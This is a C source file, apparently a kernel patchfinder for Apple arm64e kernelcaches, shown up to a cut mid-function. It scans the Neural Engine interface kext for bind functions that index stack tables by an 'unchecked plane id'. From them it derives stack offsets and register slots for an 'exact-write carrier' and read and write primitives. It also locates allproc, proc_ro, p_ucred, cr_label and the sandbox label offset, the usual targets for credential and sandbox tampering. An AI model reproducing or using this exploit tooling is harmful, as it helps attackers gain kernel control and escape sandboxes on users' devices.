#include "kpf.h"

#include <compression.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>

#define KPF_MH_MAGIC_64 0xfeedfacfu
#define KPF_LC_SEGMENT_64 0x19u
#define KPF_LC_UUID 0x1bu
#define KPF_LC_FILESET_ENTRY 0x80000035u

#define KPF_MAX_SEGMENTS 32
#define KPF_SCRATCH_SIZE 0x3000ull
#define KPF_TRACE_RING_OFFSET 0x4a28ull
#define KPF_TRACE_RING_SIZE 0x18000ull
#define KPF_HOST_ENTRY_STRIDE 0x28ull
#define KPF_BIND_TABLE_OFFSET 0x2cu
#define KPF_BIND_SIZE_TABLE_OFFSET 0x1cu
#define KPF_LEGACY_AUX_LINK_OFFSET 0x2748u

typedef struct {
    char name[17];
    uint64_t vmaddr, vmsize, fileoff, filesize;
    uint64_t lastSectionEnd;
} KPFSegment;

typedef struct {
    uint64_t vmaddr, fileoff;
    KPFSegment segments[KPF_MAX_SEGMENTS];
    unsigned segmentCount;
    int present;
} KPFImage;

typedef struct {
    const uint8_t *data;
    size_t size;
    KPFImage top, kernel, ane, graphics, sandbox;
    uint64_t highestImageDataEnd;  // below __LINKINFO
    uint64_t linkinfo;
    char *error;
    size_t errorSize;
} KPFContext;

static int kpf_fail(KPFContext *c, const char *format, ...) {
    if (c->error && c->errorSize) {
        va_list args;
        va_start(args, format);
        vsnprintf(c->error, c->errorSize, format, args);
        va_end(args);
    }
    return -1;
}

static uint32_t rd32(const uint8_t *p) {
    uint32_t v;
    memcpy(&v, p, 4);
    return v;
}

static uint64_t rd64(const uint8_t *p) {
    uint64_t v;
    memcpy(&v, p, 8);
    return v;
}

static const KPFSegment *kpf_segment(const KPFImage *image, const char *name) {
    for (unsigned i = 0; i < image->segmentCount; ++i) {
        if (!strcmp(image->segments[i].name, name)) return &image->segments[i];
    }
    return NULL;
}

static int kpf_parse_image(KPFContext *c, uint64_t fileoff, KPFImage *image,
                           char *uuid, size_t uuidSize) {
    if (fileoff > c->size || c->size - fileoff < 32) return -1;
    const uint8_t *h = c->data + fileoff;
    if (rd32(h) != KPF_MH_MAGIC_64) return -1;
    uint32_t ncmds = rd32(h + 16), sizeofcmds = rd32(h + 20);
    if (sizeofcmds > c->size - fileoff - 32) return -1;
    const uint8_t *p = h + 32, *end = p + sizeofcmds;
    image->fileoff = fileoff;
    image->segmentCount = 0;
    for (uint32_t i = 0; i < ncmds; ++i) {
        if ((size_t)(end - p) < 8) return -1;
        uint32_t cmd = rd32(p), cmdsize = rd32(p + 4);
        if (cmdsize < 8 || cmdsize > (size_t)(end - p)) return -1;
        if (cmd == KPF_LC_SEGMENT_64 && cmdsize >= 72 &&
            image->segmentCount < KPF_MAX_SEGMENTS) {
            KPFSegment *s = &image->segments[image->segmentCount++];
            memcpy(s->name, p + 8, 16);
            s->name[16] = 0;
            s->vmaddr = rd64(p + 24);
            s->vmsize = rd64(p + 32);
            s->fileoff = rd64(p + 40);
            s->filesize = rd64(p + 48);
            s->lastSectionEnd = s->vmaddr;
            uint32_t nsects = rd32(p + 64);
            if ((uint64_t)nsects * 80 + 72 <= cmdsize) {
                for (uint32_t j = 0; j < nsects; ++j) {
                    const uint8_t *sec = p + 72 + (size_t)j * 80;
                    uint64_t end64 = rd64(sec + 32) + rd64(sec + 40);
                    if (end64 > s->lastSectionEnd &&
                        end64 <= s->vmaddr + s->vmsize) {
                        s->lastSectionEnd = end64;
                    }
                }
            }
        } else if (cmd == KPF_LC_UUID && cmdsize >= 24 && uuid) {
            const uint8_t *u = p + 8;
            snprintf(uuid, uuidSize,
                     "%02X%02X%02X%02X-%02X%02X-%02X%02X-%02X%02X-"
                     "%02X%02X%02X%02X%02X%02X",
                     u[0], u[1], u[2], u[3], u[4], u[5], u[6], u[7], u[8],
                     u[9], u[10], u[11], u[12], u[13], u[14], u[15]);
        }
        p += cmdsize;
    }
    image->present = 1;
    return 0;
}

static int kpf_matches_ane(const char *name) {
    // com.apple.driver.AppleH<digits>ANEInterface
    const char *prefix = "com.apple.driver.AppleH";
    size_t n = strlen(prefix);
    if (strncmp(name, prefix, n)) return 0;
    const char *p = name + n;
    if (*p < '0' || *p > '9') return 0;
    while (*p >= '0' && *p <= '9') ++p;
    return !strcmp(p, "ANEInterface");
}

// File offset of a virtual address. Fileset images keep the collection's
// file offsets, so the top-level segments translate every address.
static int kpf_v2o(const KPFContext *c, uint64_t va, size_t length,
                   size_t *offset) {
    for (unsigned i = 0; i < c->top.segmentCount; ++i) {
        const KPFSegment *s = &c->top.segments[i];
        if (va >= s->vmaddr && va - s->vmaddr < s->filesize &&
            length <= s->filesize - (va - s->vmaddr)) {
            uint64_t off = s->fileoff + (va - s->vmaddr);
            if (off > c->size || length > c->size - off) return -1;
            *offset = (size_t)off;
            return 0;
        }
    }
    return -1;
}

static int kpf_parse(KPFContext *c, KPFResult *r) {
    if (kpf_parse_image(c, 0, &c->top, NULL, 0)) {
        return kpf_fail(c, "not a 64-bit Mach-O fileset kernelcache");
    }
    const uint8_t *h = c->data;
    uint32_t ncmds = rd32(h + 16);
    const uint8_t *p = h + 32, *end = p + rd32(h + 20);
    unsigned aneCount = 0;
    const KPFSegment *topLink = kpf_segment(&c->top, "__LINKEDIT");
    for (uint32_t i = 0; i < ncmds; ++i) {
        uint32_t cmd = rd32(p), cmdsize = rd32(p + 4);
        if (cmd == KPF_LC_FILESET_ENTRY && cmdsize >= 32) {
            uint64_t vmaddr = rd64(p + 8), fileoff = rd64(p + 16);
            uint32_t nameOffset = rd32(p + 24);
            if (nameOffset < cmdsize &&
                memchr(p + nameOffset, 0, cmdsize - nameOffset)) {
                const char *name = (const char *)p + nameOffset;
                KPFImage scratch = {0};
                KPFImage *target = &scratch;
                char *uuid = NULL;
                if (!strcmp(name, "com.apple.kernel")) {
                    target = &c->kernel;
                    uuid = r->kernelUUID;
                } else if (!strcmp(name,
                                   "com.apple.iokit.IOMobileGraphicsFamily")) {
                    target = &c->graphics;
                } else if (!strcmp(name, "com.apple.security.sandbox")) {
                    target = &c->sandbox;
                } else if (kpf_matches_ane(name)) {
                    target = &c->ane;
                    ++aneCount;
                    snprintf(r->aneInterface, sizeof r->aneInterface, "%s",
                             name);
                }
                if (kpf_parse_image(c, fileoff, target, uuid,
                                    sizeof r->kernelUUID)) {
                    return kpf_fail(c, "malformed fileset entry %s", name);
                }
                target->vmaddr = vmaddr;
                // Track the highest writable image byte below the link-edit
                // region for the anonymous-tail scratch test.
                for (unsigned s = 0; s < target->segmentCount; ++s) {
                    const KPFSegment *seg = &target->segments[s];
                    uint64_t segEnd = seg->vmaddr + seg->vmsize;
                    if (!seg->vmsize || !strcmp(seg->name, "__LINKEDIT") ||
                        !strcmp(seg->name, "__LINKINFO")) continue;
                    if (topLink && seg->vmaddr >= topLink->vmaddr) continue;
                    if (segEnd > c->highestImageDataEnd) {
                        c->highestImageDataEnd = segEnd;
                    }
                }
            }
        }
        p += cmdsize;
        if (p > end) break;
    }
    if (!c->kernel.present) return kpf_fail(c, "no com.apple.kernel entry");
    if (!c->graphics.present) {
        return kpf_fail(c, "no IOMobileGraphicsFamily entry");
    }
    if (aneCount != 1) {
        return kpf_fail(c, "expected one AppleH*ANEInterface, found %u",
                        aneCount);
    }
    return 0;
}

// ---------------------------------------------------------------------------
// arm64 helpers

static int64_t sext(uint64_t value, unsigned bits) {
    uint64_t sign = 1ull << (bits - 1);
    return (int64_t)((value ^ sign) - sign);
}

static int is_adrp(uint32_t w) { return (w & 0x9f000000u) == 0x90000000u; }
static int is_add_imm64(uint32_t w) {
    return (w & 0xff000000u) == 0x91000000u;
}
static int is_bl(uint32_t w) { return (w & 0xfc000000u) == 0x94000000u; }
static uint64_t bl_target(uint64_t pc, uint32_t w) {
    return pc + (uint64_t)(sext(w & 0x03ffffffu, 26) * 4);
}

static uint64_t add_imm_value(uint32_t w) {
    uint64_t imm = (w >> 10) & 0xfff;
    if (w & (1u << 22)) imm <<= 12;
    return imm;
}

// ADRP xN, page ; ADD xN, xN, #lo
static int adrp_add(uint64_t pc, uint32_t adrp, uint32_t add,
                    uint64_t *address) {
    if (!is_adrp(adrp) || !is_add_imm64(add)) return -1;
    uint32_t rd = adrp & 0x1f;
    if ((add & 0x1f) != rd || ((add >> 5) & 0x1f) != rd) return -1;
    uint64_t imm21 = ((adrp >> 29) & 3) | (((adrp >> 5) & 0x7ffff) << 2);
    *address = ((pc & ~0xfffull) + ((uint64_t)sext(imm21, 21) << 12)) +
        add_imm_value(add);
    return 0;
}

// MOV Xd, Xm  (ORR Xd, XZR, Xm)
static int is_mov_reg(uint32_t w, unsigned *rd, unsigned *rm) {
    if ((w & 0xffe0ffe0u) != 0xaa0003e0u) return 0;
    *rd = w & 0x1f;
    *rm = (w >> 16) & 0x1f;
    return 1;
}

// LDR Xt, [Xn, #imm]
static int is_ldr64_imm(uint32_t w, unsigned *rt, unsigned *rn,
                        uint32_t *imm) {
    if ((w & 0xffc00000u) != 0xf9400000u) return 0;
    *rt = w & 0x1f;
    *rn = (w >> 5) & 0x1f;
    *imm = ((w >> 10) & 0xfff) * 8;
    return 1;
}

// LDP Xt1, Xt2, [Xn, #imm]
static int is_ldp64(uint32_t w, unsigned *rt1, unsigned *rt2, unsigned *rn,
                    int32_t *imm) {
    if ((w & 0xffc00000u) != 0xa9400000u) return 0;
    *rt1 = w & 0x1f;
    *rt2 = (w >> 10) & 0x1f;
    *rn = (w >> 5) & 0x1f;
    *imm = (int32_t)sext((w >> 15) & 0x7f, 7) * 8;
    return 1;
}

// STR Wt, [Xn, #imm]
static int is_str32_imm(uint32_t w, unsigned *rn, uint32_t *imm) {
    if ((w & 0xffc00000u) != 0xb9000000u) return 0;
    *rn = (w >> 5) & 0x1f;
    *imm = ((w >> 10) & 0xfff) * 4;
    return 1;
}

typedef struct {
    const uint8_t *code;
    uint64_t vmaddr;
    size_t size;
} KPFCode;

static int kpf_code(const KPFContext *c, const KPFImage *image, KPFCode *out) {
    const KPFSegment *s = kpf_segment(image, "__TEXT_EXEC");
    if (!s || s->fileoff > c->size || s->filesize > c->size - s->fileoff) {
        return -1;
    }
    out->code = c->data + s->fileoff;
    out->vmaddr = s->vmaddr;
    out->size = (size_t)s->filesize & ~(size_t)3;
    return 0;
}

static uint32_t insn_at(const KPFCode *code, uint64_t address) {
    return rd32(code->code + (address - code->vmaddr));
}

static int in_code(const KPFCode *code, uint64_t address) {
    return address >= code->vmaddr && address - code->vmaddr < code->size &&
        !(address & 3);
}

#define KPF_BTI_C 0xd503245fu
#define KPF_PACIBSP 0xd503237fu
#define KPF_PACIBSPPC 0xdac1a7feu  // arm64e.x1 kernels

// Start of the function containing `address`. Every function in the kext
// opens with a `BTI c` landing pad; the return-address signing instruction
// that follows differs between arm64e (PACIBSP) and arm64e.x1 (PACIBSPPC),
// and leaf functions have none.
static uint64_t function_start(const KPFCode *code, uint64_t address) {
    for (uint64_t a = address; in_code(code, a); a -= 4) {
        if (insn_at(code, a) == KPF_BTI_C) return a;
        if (a == code->vmaddr) break;
    }
    return 0;
}

static uint64_t function_end(const KPFCode *code, uint64_t start) {
    for (uint64_t a = start + 4; in_code(code, a); a += 4) {
        if (insn_at(code, a) == KPF_BTI_C) return a;
    }
    return code->vmaddr + code->size;
}

typedef struct {
    uint32_t frameSize;
    int32_t slot[31];  // offset from the settled SP, -1 when not saved
} KPFFrame;

// Both prologue shapes the kext uses:
//   SUB SP, SP, #N ; STP ..., [SP, #off] ...
//   STP X28, X27, [SP, #-0x60]! ; STP ... ; ADD X29, SP, #0x50 ; SUB SP, SP, #N
static int parse_prologue(const KPFCode *code, uint64_t start,
                          KPFFrame *frame) {
    int64_t sp = 0;  // current SP relative to the entry SP
    int64_t raw[31];
    int saved[31] = {0};
    int sawSave = 0;
    for (int i = 0; i < 31; ++i) frame->slot[i] = -1;
    uint64_t a = start;
    for (int n = 0; n < 24 && in_code(code, a); ++n, a += 4) {
        uint32_t w = insn_at(code, a);
        if (w == KPF_BTI_C || w == KPF_PACIBSP || w == KPF_PACIBSPPC) continue;
        if ((w & 0xff8003ffu) == 0xd10003ffu) {  // SUB SP, SP, #imm
            sp -= (int64_t)add_imm_value(w);
            continue;
        }
        if ((w & 0xffc003e0u) == 0xa98003e0u ||  // STP pre-index on SP
            (w & 0xffc003e0u) == 0xa90003e0u) {  // STP signed offset on SP
            int64_t imm = sext((w >> 15) & 0x7f, 7) * 8;
            unsigned rt1 = w & 0x1f, rt2 = (w >> 10) & 0x1f;
            int64_t base;
            if ((w & 0xffc003e0u) == 0xa98003e0u) {
                sp += imm;
                base = sp;
            } else {
                base = sp + imm;
            }
            if (rt1 < 31) { raw[rt1] = base; saved[rt1] = 1; }
            if (rt2 < 31) { raw[rt2] = base + 8; saved[rt2] = 1; }
            sawSave = 1;
            continue;
        }
        if ((w & 0xff8003ffu) == 0x910003fdu) continue;  // ADD X29, SP, #imm
        break;
    }
    if (!sawSave || sp >= 0 || sp < -0x10000) return -1;
    frame->frameSize = (uint32_t)(-sp);
    for (int i = 0; i < 31; ++i) {
        if (saved[i]) frame->slot[i] = (int32_t)(raw[i] - sp);
    }
    return 0;
}

// Address of an exact NUL-delimited C string inside [vmaddr, vmaddr+size).
static uint64_t find_cstring(const KPFContext *c, const KPFSegment *segment,
                             const char *text) {
    if (!segment || segment->fileoff > c->size ||
        segment->filesize > c->size - segment->fileoff) return 0;
    const uint8_t *base = c->data + segment->fileoff;
    size_t size = (size_t)segment->filesize, length = strlen(text);
    if (size < length + 2) return 0;
    for (size_t i = 1; i + length < size; ++i) {
        if (base[i - 1] == 0 && base[i] == (uint8_t)text[0] &&
            !memcmp(base + i, text, length + 1)) {
            return segment->vmaddr + i;
        }
    }
    return 0;
}

#define KPF_MAX_REFS 64

// Distinct functions holding an ADRP/ADD reference to `target`.
static unsigned functions_referencing(const KPFCode *code, uint64_t target,
                                      uint64_t *out, unsigned capacity) {
    unsigned count = 0;
    uint64_t page = target & ~0xfffull;
    uint32_t low = (uint32_t)(target & 0xfff);
    for (size_t off = 0; off + 8 <= code->size; off += 4) {
        uint32_t w = rd32(code->code + off);
        if (!is_adrp(w)) continue;
        uint32_t next = rd32(code->code + off + 4);
        if (!is_add_imm64(next) || ((next >> 10) & 0xfff) != low) continue;
        uint64_t pc = code->vmaddr + off, address = 0;
        if (adrp_add(pc, w, next, &address) || address != target) continue;
        (void)page;
        uint64_t start = function_start(code, pc);
        if (!start) continue;
        unsigned i = 0;
        for (; i < count; ++i) if (out[i] == start) break;
        if (i == count && count < capacity) out[count++] = start;
    }
    return count;
}

// Call sites of `target`.
static unsigned call_sites(const KPFCode *code, uint64_t target,
                           uint64_t rangeStart, uint64_t rangeEnd,
                           uint64_t *out, unsigned capacity) {
    unsigned count = 0;
    for (uint64_t a = rangeStart; a < rangeEnd; a += 4) {
        uint32_t w = insn_at(code, a);
        if (is_bl(w) && bl_target(a, w) == target) {
            if (count < capacity) out[count] = a;
            ++count;
        }
    }
    return count;
}

static int callee_saved(unsigned reg) { return reg >= 19 && reg <= 28; }

static int kpf_ane_geometry(KPFContext *c, KPFResult *r) {
    KPFCode code;
    if (kpf_code(c, &c->ane, &code)) {
        return kpf_fail(c, "ANE interface has no __TEXT_EXEC");
    }
    const KPFSegment *text = kpf_segment(&c->ane, "__TEXT");
    uint64_t sBind = find_cstring(c, text, "populateBindIO");
    uint64_t sAll = find_cstring(c, text, "populateAllIOBinds");
    if (!sBind || !sAll) {
        return kpf_fail(c, "ANE bind function names not found");
    }

    uint64_t bindFns[KPF_MAX_REFS], allFns[KPF_MAX_REFS];
    unsigned nBind = functions_referencing(&code, sBind, bindFns, KPF_MAX_REFS);
    unsigned nAll = functions_referencing(&code, sAll, allFns, KPF_MAX_REFS);
    if (!nBind || !nAll) {
        return kpf_fail(c, "ANE bind functions are unreferenced (%u/%u)",
                        nBind, nAll);
    }

    // populateAllIOBinds hands populateBindIO a stack record in x2.
    uint64_t helper = 0, bind = 0;
    uint32_t recordOffset = 0;
    for (unsigned i = 0; i < nAll && !helper; ++i) {
        uint64_t end = function_end(&code, allFns[i]);
        for (unsigned j = 0; j < nBind && !helper; ++j) {
            uint64_t sites[8];
            unsigned n = call_sites(&code, bindFns[j], allFns[i], end, sites, 8);
            if (!n || n > 8) continue;
            uint32_t offset = 0;
            int consistent = 1;
            for (unsigned k = 0; k < n && consistent; ++k) {
                uint32_t found = 0;
                int have = 0;
                for (int back = 1; back <= 10; ++back) {
                    uint64_t a = sites[k] - 4ull * back;
                    if (a < allFns[i]) break;
                    uint32_t w = insn_at(&code, a);
                    if (is_bl(w)) break;
                    if ((w & 0xff8003ffu) == 0x910003e2u) {  // ADD X2, SP, #
                        found = (uint32_t)add_imm_value(w);
                        have = 1;
                        break;
                    }
                }
                if (!have || (k && found != offset)) consistent = 0;
                offset = found;
            }
            if (consistent) {
                helper = allFns[i];
                bind = bindFns[j];
                recordOffset = offset;
            }
        }
    }
    if (!helper) {
        return kpf_fail(c, "populateAllIOBinds -> populateBindIO not matched");
    }

    // populateBindIO indexes record+0x2c (value) and record+0x1c (size) by
    // the unchecked plane id.
    {
        uint64_t end = function_end(&code, bind);
        int haveValue = 0, haveSize = 0, havePlane = 0;
        for (uint64_t a = bind; a < end; a += 4) {
            uint32_t w = insn_at(&code, a);
            uint32_t imm = UINT32_MAX;
            if ((w & 0xffc00000u) == 0x91000000u) {  // ADD Xd, Xn, #imm
                imm = (w >> 10) & 0xfff;
            } else if ((w & 0xbfe00c00u) == 0xb8000c00u) {
                // STR Wt/Xt, [Xn, #simm]!  (table base formed by writeback)
                imm = (w >> 12) & 0x1ff;
            } else if ((w & 0xffc00000u) == 0xb9400000u &&
                       ((w >> 10) & 0xfff) * 4 == 0x84) {
                havePlane = 1;  // LDR Wt, [Xn, #0x84]: the plane id
            }
            if (imm == KPF_BIND_TABLE_OFFSET) haveValue = 1;
            if (imm == KPF_BIND_SIZE_TABLE_OFFSET) haveSize = 1;
        }
        if (!haveValue || !haveSize || !havePlane) {
            return kpf_fail(c, "populateBindIO plane tables moved");
        }
    }

    KPFFrame helperFrame, mainFrame;
    if (parse_prologue(&code, helper, &helperFrame)) {
        return kpf_fail(c, "populateAllIOBinds prologue not understood");
    }
    uint32_t table = recordOffset + KPF_BIND_TABLE_OFFSET;
    if (table + 16 > helperFrame.frameSize) {
        return kpf_fail(c, "plane table outside populateAllIOBinds frame");
    }

    // traverseAllProcedureAndOperationGraphs is the only caller.
    uint64_t sites[4];
    unsigned n = call_sites(&code, helper, code.vmaddr,
                            code.vmaddr + code.size, sites, 4);
    if (n != 1) {
        return kpf_fail(c, "populateAllIOBinds has %u callers", n);
    }
    uint64_t helperSite = sites[0];
    uint64_t mainFn = function_start(&code, helperSite);
    if (!mainFn || parse_prologue(&code, mainFn, &mainFrame)) {
        return kpf_fail(c, "traverse prologue not understood");
    }

    r->fnPopulateBindIO = bind;
    r->fnPopulateAllIOBinds = helper;
    r->fnTraverse = mainFn;
    r->helperFrameSize = helperFrame.frameSize;
    r->mainFrameSize = mainFrame.frameSize;
    r->bindRecordStackOffset = recordOffset;
    r->planeTableStackOffset = table;
    for (int reg = 19; reg <= 30; ++reg) {
        if (helperFrame.slot[reg] < 0 || mainFrame.slot[reg] < 0) {
            return kpf_fail(c, "x%d is not saved by the bind frames", reg);
        }
        uint32_t h = (uint32_t)helperFrame.slot[reg] - table;
        uint32_t m = helperFrame.frameSize + (uint32_t)mainFrame.slot[reg] -
            table;
        if ((h & 3) || (m & 3) || (uint32_t)helperFrame.slot[reg] < table) {
            return kpf_fail(c, "saved x%d is not plane aligned", reg);
        }
        r->helperSavedPlane[reg] = h / 4;
        r->mainSavedPlane[reg] = m / 4;
    }

    // Arguments of the populateAllIOBinds call: x0 this, x2 procedure,
    // x3 the object the next stage stores through.
    unsigned argReg[4] = {31, 31, 31, 31};
    int32_t stackSlot[31];
    for (int i = 0; i < 31; ++i) stackSlot[i] = -1;
    for (int back = 1; back <= 12; ++back) {
        uint64_t a = helperSite - 4ull * back;
        if (a < mainFn) break;
        uint32_t w = insn_at(&code, a);
        if (is_bl(w)) break;
        unsigned rd, rm, rt, rt2, rn;
        uint32_t imm;
        int32_t simm;
        if (is_mov_reg(w, &rd, &rm) && rd < 4 && argReg[rd] == 31) {
            argReg[rd] = rm;
        } else if (is_ldr64_imm(w, &rt, &rn, &imm) && rn == 31 && rt < 31 &&
                   stackSlot[rt] < 0) {
            stackSlot[rt] = (int32_t)imm;
        } else if (is_ldp64(w, &rt, &rt2, &rn, &simm) && rn == 31 &&
                   simm >= 0) {
            if (rt < 31 && stackSlot[rt] < 0) stackSlot[rt] = simm;
            if (rt2 < 31 && stackSlot[rt2] < 0) stackSlot[rt2] = simm + 8;
        }
    }
    if (!callee_saved(argReg[0]) || !callee_saved(argReg[2]) ||
        !callee_saved(argReg[3])) {
        return kpf_fail(c, "populateAllIOBinds arguments not in saved "
                        "registers (x0=x%u x2=x%u x3=x%u)", argReg[0],
                        argReg[2], argReg[3]);
    }
    // The write register must survive the call and feed the next stage.
    {
        int reused = 0;
        for (int forward = 1; forward <= 12; ++forward) {
            uint64_t a = helperSite + 4ull * forward;
            uint32_t w = insn_at(&code, a);
            unsigned rd, rm;
            if (is_mov_reg(w, &rd, &rm) && rd == 3 && rm == argReg[3]) {
                reused = 1;
            }
            if (is_bl(w)) break;
        }
        if (!reused) {
            return kpf_fail(c, "x%u is not reused after populateAllIOBinds",
                            argReg[3]);
        }
    }
    r->thisRegister = argReg[0];
    r->thisLowPlane = r->helperSavedPlane[argReg[0]];
    r->procedureRegister = argReg[2];
    r->procedureLowPlane = r->helperSavedPlane[argReg[2]];
    r->writeRegister = argReg[3];
    r->writeLowPlane = r->helperSavedPlane[argReg[3]];
    r->framePointerLowPlane = r->helperSavedPlane[29];
    // Builds that keep the procedure pointer in a spilled slot reload it
    // right before the call; the exact-write carrier rewrites that slot.
    // Builds that keep it live in a register have no such slot (plane 0),
    // which the profile builder reports as unsupported carrier geometry.
    if (stackSlot[argReg[2]] >= 0) {
        uint32_t delta = helperFrame.frameSize +
            (uint32_t)stackSlot[argReg[2]] - table;
        if (delta & 3) return kpf_fail(c, "procedure slot not plane aligned");
        r->callerProcedureStackOffset = (uint32_t)stackSlot[argReg[2]];
        r->callerProcedureLowPlane = delta / 4;
    }

    // programLoadFromMachoFile: context in x3, optional post-object pair in
    // x0/x1, and the result object it fills at +0x48/+0x90 afterwards.
    n = call_sites(&code, mainFn, code.vmaddr, code.vmaddr + code.size,
                   sites, 4);
    if (n != 1) return kpf_fail(c, "traverse has %u callers", n);
    uint64_t mainSite = sites[0];
    uint64_t loadFn = function_start(&code, mainSite);
    if (!loadFn) return kpf_fail(c, "programLoad start not found");
    uint64_t loadEnd = function_end(&code, loadFn);
    r->fnProgramLoad = loadFn;

    unsigned contextReg = 31;
    uint32_t pair[2] = {0, 0};
    unsigned pairBase[2] = {31, 31};
    for (int back = 1; back <= 14; ++back) {
        uint64_t a = mainSite - 4ull * back;
        if (a < loadFn) break;
        uint32_t w = insn_at(&code, a);
        if (is_bl(w)) break;
        unsigned rd, rm, rt, rn;
        uint32_t imm;
        if (is_mov_reg(w, &rd, &rm) && rd == 3 && contextReg == 31) {
            contextReg = rm;
        } else if (is_ldr64_imm(w, &rt, &rn, &imm) && rt < 2 &&
                   pairBase[rt] == 31) {
            pairBase[rt] = rn;
            pair[rt] = imm;
        }
    }
    if (!callee_saved(contextReg)) {
        return kpf_fail(c, "programLoad context is not a saved register");
    }
    r->readContextRegister = contextReg;
    r->readContextLowPlane = r->mainSavedPlane[contextReg];
    if (pairBase[0] == contextReg && pairBase[1] == contextReg &&
        pair[1] == pair[0] + 8) {
        r->rawPostObjectLinkOffset = pair[0];
        r->readPostObjectLinkOffset =
            pair[0] == KPF_LEGACY_AUX_LINK_OFFSET ? 0 : pair[0];
    }

    unsigned sink = 31;
    for (unsigned reg = 19; reg <= 28 && sink == 31; ++reg) {
        int low = 0, high = 0;
        for (uint64_t a = mainSite + 4; a < loadEnd; a += 4) {
            unsigned rn;
            uint32_t imm;
            if (!is_str32_imm(insn_at(&code, a), &rn, &imm) || rn != reg) {
                continue;
            }
            if (imm == 0x48) low = 1;
            if (imm == 0x90) high = 1;
        }
        if (low && high) sink = reg;
    }
    if (sink == 31) {
        return kpf_fail(c, "programLoad result object register not found");
    }
    r->readSinkRegister = sink;
    r->readSinkLowPlane = r->mainSavedPlane[sink];
    return 0;
}

// ---------------------------------------------------------------------------
// process and sandbox layout

static void kpf_process_layout(KPFContext *c, KPFResult *r) {
    KPFCode code;
    if (kpf_code(c, &c->kernel, &code)) return;

    // allproc and zombproc are adjacent list heads; proc_iterate walks both
    // and also reads p_pid from each entry.
    const KPFSegment *text = kpf_segment(&c->kernel, "__TEXT");
    uint64_t name = find_cstring(c, text, "proc_iterate");
    uint64_t reference = 0;
    if (name) {
        for (size_t off = 0; off + 8 <= code.size && !reference; off += 4) {
            uint64_t address = 0;
            if (!adrp_add(code.vmaddr + off, rd32(code.code + off),
                          rd32(code.code + off + 4), &address) &&
                address == name) reference = code.vmaddr + off;
        }
    }
    if (reference) {
        // The name is referenced from the function's cold tail. Walk back
        // over the body and take the adjacent pair of list heads loaded
        // closest to it. Function boundaries are not used: kernels for
        // A13/A14 carry no BTI landing pads.
        const KPFSegment *data = kpf_segment(&c->kernel, "__DATA");
        uint64_t globals[96];
        unsigned count = 0;
        uint64_t low = reference > code.vmaddr + 0x1400 ? reference - 0x1400 :
            code.vmaddr;
        for (uint64_t a = reference; a >= low + 4 && count < 96; a -= 4) {
            uint32_t w = insn_at(&code, a - 4), next = insn_at(&code, a);
            unsigned rt, rn;
            uint32_t imm;
            if (!is_adrp(w) || !is_ldr64_imm(next, &rt, &rn, &imm) ||
                rn != (w & 0x1f)) continue;
            uint64_t imm21 = ((w >> 29) & 3) | (((w >> 5) & 0x7ffff) << 2);
            uint64_t target = (((a - 4) & ~0xfffull) +
                ((uint64_t)sext(imm21, 21) << 12)) + imm;
            if (!data || target < data->vmaddr ||
                target >= data->vmaddr + data->vmsize) continue;
            globals[count++] = target;
            for (unsigned j = 0; j + 1 < count && !r->allproc; ++j) {
                if (globals[j] == target + 8) r->allproc = target;
                if (target == globals[j] + 8) r->allproc = globals[j];
            }
            if (r->allproc) break;
        }
        if (r->allproc) r->procPidOffset = 0x60;
    }

    // Accessors that validate the proc_ro back-reference:
    //   ldr x1, [x0, #p_proc_ro] ... ldr x8, [x1] ; cmp x8, x0 ; b.ne panic
    //   ldr x0, [x1, #field] ; ... ; retab
    // The most frequently returned 64-bit field is p_ucred.
    unsigned votes[64] = {0}, roVotes[64] = {0};
    for (size_t off = 0; off + 16 <= code.size; off += 4) {
        if (rd32(code.code + off) != 0xf9400028u ||  // ldr x8, [x1]
            rd32(code.code + off + 4) != 0xeb00011fu ||  // cmp x8, x0
            (rd32(code.code + off + 8) & 0xff00001fu) != 0x54000001u) {
            continue;  // b.ne
        }
        uint32_t w = rd32(code.code + off + 12);
        unsigned rt, rn;
        uint32_t imm;
        if (!is_ldr64_imm(w, &rt, &rn, &imm) || rt != 0 || rn != 1 ||
            imm >= 64 * 8) continue;
        ++votes[imm / 8];
        for (int back = 1; back <= 48 && (size_t)back * 4 <= off; ++back) {
            uint32_t b = rd32(code.code + off - 4 * (size_t)back);
            if (is_ldr64_imm(b, &rt, &rn, &imm) && rt == 1 && rn == 0 &&
                imm < 64 * 8) {
                ++roVotes[imm / 8];
                break;
            }
            if (b == KPF_BTI_C) break;
        }
    }
    unsigned bestCred = 0, bestRO = 0;
    for (unsigned i = 1; i < 64; ++i) {
        if (votes[i] > votes[bestCred]) bestCred = i;
        if (roVotes[i] > roVotes[bestRO]) bestRO = i;
    }
    if (votes[bestCred] >= 2 && roVotes[bestRO] >= 2) {
        r->procROOffset = bestRO * 8;
        r->procROCredOffset = bestCred * 8;
    }

    // The sandbox kext authenticates cr_label with a fixed discriminator:
    //   ldr x16, [x0, #cr_label]! ; mov x17, x0 ; movk x17, #0x8b90, lsl #48
    for (unsigned i = 0; i < c->sandbox.segmentCount; ++i) {
        const KPFSegment *seg = &c->sandbox.segments[i];
        if (strcmp(seg->name, "__TEXT_EXEC") || seg->fileoff > c->size ||
            seg->filesize > c->size - seg->fileoff) continue;
        const uint8_t *base = c->data + seg->fileoff;
        unsigned labelVotes[64] = {0};
        for (size_t off = 8; off + 4 <= seg->filesize; off += 4) {
            if (rd32(base + off) != 0xf2f17211u) continue;  // movk x17,#0x8b90,lsl#48
            uint32_t load = rd32(base + off - 8);
            // ldr x16, [xN, #simm9]!
            if ((load & 0xffe00c1fu) != 0xf8400c10u) continue;
            uint32_t simm = (load >> 12) & 0x1ff;
            if (simm < 64 * 8 && !(simm & 7)) ++labelVotes[simm / 8];
        }
        unsigned best = 0;
        for (unsigned k = 1; k < 64; ++k) {
            if (labelVotes[k] > labelVotes[best]) best = k;
        }
        if (labelVotes[best]) {
            r->credLabelOffset = best * 8;
            // Sandbox registers as the second MAC policy: l_perpolicy[1].
            r->labelSandboxOffset = 0x10;
        }
    }
}

// ---------------------------------------------------------------------------
// host_statistics64 cache table

static int kpf_fixup(const KPFContext *c, const KPFResult *r, uint64_t slot,
                     uint64_t *target) {
    size_t off;
    if (kpf_v2o(c, slot, 8, &off)) return -1;
    uint64_t raw = rd64(c->data + off);
    if (!raw) return -1;
    if ((raw >> 48) == 0xffff) {  // already a plain pointer
        *target = raw;
        return 0;
    }
    // DYLD_CHAINED_PTR_64_KERNEL_CACHE / ARM64E_KERNEL: the low 30 bits are
    // an offset from the collection's first segment.
